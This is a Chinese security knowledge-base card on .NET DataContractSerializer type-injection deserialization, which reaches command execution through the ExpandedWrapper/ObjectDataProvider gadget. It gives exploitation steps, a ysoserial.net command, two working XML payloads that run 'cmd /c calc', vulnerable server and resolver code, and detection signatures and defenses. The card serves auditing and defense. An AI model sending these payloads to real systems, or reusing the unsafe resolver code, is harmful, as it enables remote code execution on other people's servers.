---
id: web-dotnet-deser-datacontractserializer-type-odp-expandedwrapper-rce
title: DataContractSerializer 反序列化类型注入：root type 属性 / knownTypes / 不安全 DataContractResolver 可控类型，ExpandedWrapper<Process,ObjectDataProvider> 触发 Process.Start
type: scenario
domain: web
path: web/dotnet/deserialization
technique: datacontractserializer-type-injection-odp-expandedwrapper
tags:
- dotnet
- deserialization
- datacontractserializer
- objectdataprovider
- expandedwrapper
- datacontractresolver
- known-types
- wcf
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V905
  verified_at: '2026-11-17T13:38:13+08:00'
  notes: 已对照原文与6图核对：图01构造函数/knownTypes/DataContractResolver属性与ReadObject重载；图02-04 SessionViewStateHistoryItem私类经Type.GetType取嵌套类、反序列化构造函数内LosFormatter.Deserialize(s)；图05局部变量declaredType=System.Object、typeName=System.Windows.Data.ObjectDataProvider、typeNamespace=PresentationFramework, Version=4.0.0.0,...；图06 MyDataContractResolver的Type.GetType+Assembly.Load(typeNamespace)；root type ExpandedWrapper`2[[Process],[ObjectDataProvider]],System.Data.Services与ProjectedProperty0.MethodName=Start、MethodParameters cmd//c calc、ObjectInstance z:Ref=ref1均与原文一致；审计四点(根type属性/knownTypes/DataContractResolver/IDataContractSurrogate)同原文。修正：利用步骤yso命令由-c "cmd /c calc"改为-c calc（ODP gadget自带cmd /c前缀，与原文载荷参数cmd//c calc一致），已同步knowledge与staging。与同批9100 DataContractJsonSerializer卡：不同序列化器(JSON vs XML)、不同gadget(WindowsPrincipal二次BinaryFormatter vs ExpandedWrapper/ODP Start)，不重复；与XmlSerializer ExpandedWrapper卡入口不同。未验证点：PoC未执行；原文未标注版本未设affected_versions；frontmatter无sources/source_url；CVE-2021-28482仅为原文提及的应用案例，未列入cve字段。
url: /docs/web/dotnet/deserialization/web-dotnet-deser-datacontractserializer-type-odp-expandedwrapper-rce/
draft: false
kb_aliases:
- DataContractSerializer 反序列化
- DataContractSerializer 类型注入
- ExpandedWrapper ObjectDataProvider
- DataContractResolver 绕过 knownTypes
- ObjectDataProvider Start 链
- Exchange CVE-2021-28482 相关反序列化
---

## 一句话结论

`DataContractSerializer` 自身不在 XML 里写类型，但类型由构造函数参数决定：当应用从请求 XML 的 `type` 属性取类型（`Type.GetType(...)` 后 `new DataContractSerializer(type)`）、或用 `knownTypes`、或传入自定义 `DataContractResolver` 且解析器用 `Type.GetType`/`Assembly.Load` 无白名单加载时，攻击者即可指定任意类型；用 ysoserial.net 的 `ExpandedWrapper<Process, ObjectDataProvider>` 载荷（`ProjectedProperty0.MethodName=Start`、参数 `cmd`/`/c calc`、`ObjectInstance` 引用 `ExpandedElement`）反序列化即触发 `Process.Start` 执行命令。

## 原理

- **类型来源就是安全边界**：`DataContractSerializer` 只序列化字段值，不像 `NetDataContractSerializer` 那样在 XML 中携带 `z:Type`/`z:Assembly`；反序列化哪些 CLR 类型由构造它的 `Type`/`knownTypes`/`DataContractResolver` 决定。若这些来自不可信输入，就等价于把类型选择权交给了攻击者。
- **直接类型可控**：常见写法是从请求 XML 读 `type` 属性再 `new DataContractSerializer(Type.GetType(typeNode.InnerText))` / `ReadObject(...)`。攻击者把 type 设为 `System.Data.Services.Internal.ExpandedWrapper`2[[System.Diagnostics.Process, System, ...],[System.Windows.Data.ObjectDataProvider, PresentationFramework, ...]], System.Data.Services, ...`，DS 按攻击者给定的类型构造对象图。
- **ExpandedWrapper + ObjectDataProvider 为什么执行命令**：`ExpandedWrapper<T1,T2>` 把投影属性附加到被包装对象上；载荷中 `ExpandedElement` 为一个 `Process` 实例（`__identity` 标记），`ProjectedProperty0` 为 `ObjectDataProvider`，其 `MethodName="Start"`、`MethodParameters=["cmd","/c calc"]`、`ObjectInstance` 通过 `z:Ref` 指回该 `Process` 实例。反序列化到 `ObjectDataProvider` 时它会调用 `MethodName` 指定的方法（`Process.Start(string,string)`），命令执行。该链在 XML 反序列化场景常被称为 `ExpandedWrapper` 包装链。
- **knownTypes 可控**：构造函数第二参数若来自用户可影响的集合，效果等同直接 type 可控。
- **DataContractResolver 绕过已知类型限制**：当声明的类型固定（如 `[DataContract] class MyClass { [DataMember] public object o; }`）但字段是 `object` 时，序列化器对实际值类型会调用自定义 `DataContractResolver.ResolveName(typeName, typeNamespace, ...)`。原文示例解析器直接 `Type.GetType(typeName, false)`，失败再 `Assembly.Load(typeNamespace).GetType(typeName, false)`，没有任何白名单；XML 中 `i:type="a:System.Windows.Data.ObjectDataProvider" xmlns:a="PresentationFramework, Version=4.0.0.0, ..."` 就会把 `PresentationFramework` 当作程序集名加载并解析出 ODP，从而把 `ObjectInstance` 设为 `System.Diagnostics.Process`（附 `__identity`）执行命令。演示中 `declaredType` 为 `System.Object`、`typeName` 为 `System.Windows.Data.ObjectDataProvider`、`typeNamespace` 为 `PresentationFramework, Version=4.0.0.0, PublicKeyToken=...`，说明解析器把"命名空间"当程序集名用。
- **边界**：`DataContractSerializer` 默认不调用目标对象构造函数（部分信任模式文档指出），因此常见 gadget 依赖反序列化设置字段/回调而非构造器副作用；`IDataContractSurrogate` 也是同类审计点（原文未展开）。

## 触发条件

- 应用使用 `DataContractSerializer.ReadObject` 处理攻击者可控 XML，且类型参数可控：直接读 XML `type` 属性、knownTypes 可控，或传入自定义 `DataContractResolver`。
- 目标进程具备所需程序集：`System.Data.Services`（ExpandedWrapper）、`PresentationFramework`（ObjectDataProvider）；.NET Framework 环境。
- 反序列化端未按白名单限制类型/解析器，未禁用 ODP、Process 等危险类型。

## 利用步骤

1. 审计/探测：搜索 `DataContractSerializer`、`ReadObject`、`Type.GetType`、`knownTypes`、`DataContractResolver`；确认类型参数是否来自请求（如 `<root type="...">`）。
2. 生成载荷：`ysoserial.exe -f DataContractSerializer -g ObjectDataProvider -c calc`（yso 输出的 root 携带 ExpandedWrapper 类型，内部 `ExpandedElement`+`ProjectedProperty0`，ODP gadget 自带 cmd /c 前缀，故 -c 只写命令本体）；或直接使用原文载荷，把命令替换为实际命令。
3. 提交 XML：外层包 `<root type="...ExpandedWrapper...">`，内层为 `ExpandedWrapperOfProcessObjectDataProvider...` 节点。
4. 若类型固定但存在 `object` 字段 + 不安全 resolvers：提交 `i:type` 指向 `System.Windows.Data.ObjectDataProvider`、命名空间写 `PresentationFramework, Version=4.0.0.0, ...`，`ObjectInstance` 指向带 `__identity` 的 `Process`，参数写 `cmd`/`/c <command>`。
5. 观察命令执行（弹计算器/DNSlog/回连）；异常堆栈可定位到 `DataContractSerializer` 与 `ObjectDataProvider.InvokeMethodOnInstance`。

## PoC

直接类型可控时的最小 XML（原文 yso 载荷节选，命令为 calc）：

```xml
<root type="System.Data.Services.Internal.ExpandedWrapper`2[[System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089],[System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35]],System.Data.Services, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089">
  <ExpandedWrapperOfProcessObjectDataProviderpaO_SOqJL xmlns="http://schemas.datacontract.org/2004/07/System.Data.Services.Internal">
    <ExpandedElement z:Id="ref1">
      <__identity i:nil="true" xmlns="http://schemas.datacontract.org/2004/07/System"/>
    </ExpandedElement>
    <ProjectedProperty0 xmlns:a="http://schemas.datacontract.org/2004/07/System.Windows.Data">
      <a:MethodName>Start</a:MethodName>
      <a:MethodParameters xmlns:b="http://schemas.microsoft.com/2003/10/Serialization/Arrays">
        <b:anyType i:type="c:string">cmd</b:anyType>
        <b:anyType i:type="c:string">/c calc</b:anyType>
      </a:MethodParameters>
      <a:ObjectInstance z:Ref="ref1"/>
    </ProjectedProperty0>
  </ExpandedWrapperOfProcessObjectDataProviderpaO_SOqJL>
</root>
```

服务端易受攻击写法（原文）：

```csharp
XmlNode rootNode = xmlDocument.SelectSingleNode("root");
XmlNode typeNode = rootNode.Attributes.GetNamedItem("type");
DataContractSerializer ser = new DataContractSerializer(Type.GetType(typeNode.InnerText));
ser.ReadObject(new XmlTextReader(new StringReader(rootNode.InnerXml)));
```

不安全的 DataContractResolver（原文实现，命名空间被当作程序集名加载）：

```csharp
public override Type ResolveName(string typeName, string typeNamespace, Type declaredType, DataContractResolver knownTypeResolver) {
    Type type = Type.GetType(typeName, false);
    if (type == null) type = Assembly.Load(typeNamespace).GetType(typeName, false);
    return type ?? knownTypeResolver.ResolveName(typeName, typeNamespace, declaredType, null);
}
```

对应的攻击 XML 片段（`object` 字段类型被解析为 ODP，`ObjectInstance` 为 Process）：

```xml
<o i:type="a:System.Windows.Data.ObjectDataProvider"
   xmlns:a="PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35">
  <MethodName xmlns="http://schemas.datacontract.org/2004/07/System.Windows.Data">Start</MethodName>
  <MethodParameters i:type="a:MS.Internal.Data.ParameterCollection"
      xmlns="http://schemas.datacontract.org/2004/07/System.Windows.Data">
    <b:anyType i:type="c:System.String" xmlns:b="http://schemas.microsoft.com/2003/10/Serialization/Arrays"
              xmlns:c="mscorlib, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089">calc</b:anyType>
  </MethodParameters>
  <ObjectInstance i:type="System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"
      xmlns="http://schemas.datacontract.org/2004/07/System.Windows.Data">
    <__identity i:nil="true" xmlns="http://schemas.datacontract.org/2004/07/System"/>
  </ObjectInstance>
</o>
```

## 变体与关联

- 另一条 DataContractSerializer 链：把类型设为 `System.Web.UI.MobileControls.SessionViewState+SessionViewStateHistoryItem`（`System.Web.Mobile`），其反序列化构造函数读取 `s` 字段并 `new LosFormatter().Deserialize(s)`，可在 `s` 中放 LosFormatter 序列化的 TFRP/ODP 内层 gadget，形成二次反序列化（见关联卡）。
- 同类 formatter：`DataContractJsonSerializer` 也依赖类型参数，JSON 版类型注入见关联卡；`NetDataContractSerializer` 则把类型信息直接写在 XML 中。
- 审计点：`knownTypes` 参数、`DataContractResolver`、`IDataContractSurrogate` 的实现若不做白名单，都能成为类型注入入口。
- 关联：[[web-dotnet-deser-datacontractjsonserializer-type-windowsprincipal-rce]]、[[web-dotnet-deser-netdatacontractserializer-ztype-typeconfusedelegate-rce]]、[[web-dotnet-deser-losformatter-objectstateformatter-claims-identity-second-order]]、[[web-dotnet-deser-textformattingrunproperties-xamlreader-odp-gadget]]、[[web-dotnet-deser-xmlserializer-type-expandedwrapper-xamlreader-odp]]。

## 检测与防御

- 类型必须来自代码常量：不要把请求 XML 的 `type` 属性交给 `Type.GetType`；`knownTypes` 用固定白名单集合。
- 自定义 `DataContractResolver` 不得直接 `Type.GetType`/`Assembly.Load`：应维护允许类型/程序集的显式映射表，拒绝命名空间中携带程序集信息的输入。
- 禁止 ODP、ExpandedWrapper、Process 等危险类型进入反序列化图；升级到启用类型限制的序列化器实现，并对 `ReadObject` 入口做输入校验。
- 检测 XML 中的 `ExpandedWrapper`、`System.Data.Services.Internal`、`ObjectDataProvider`、`Process`、`PresentationFramework, Version=` 等特征；监控反序列化进程启动子进程的行为。
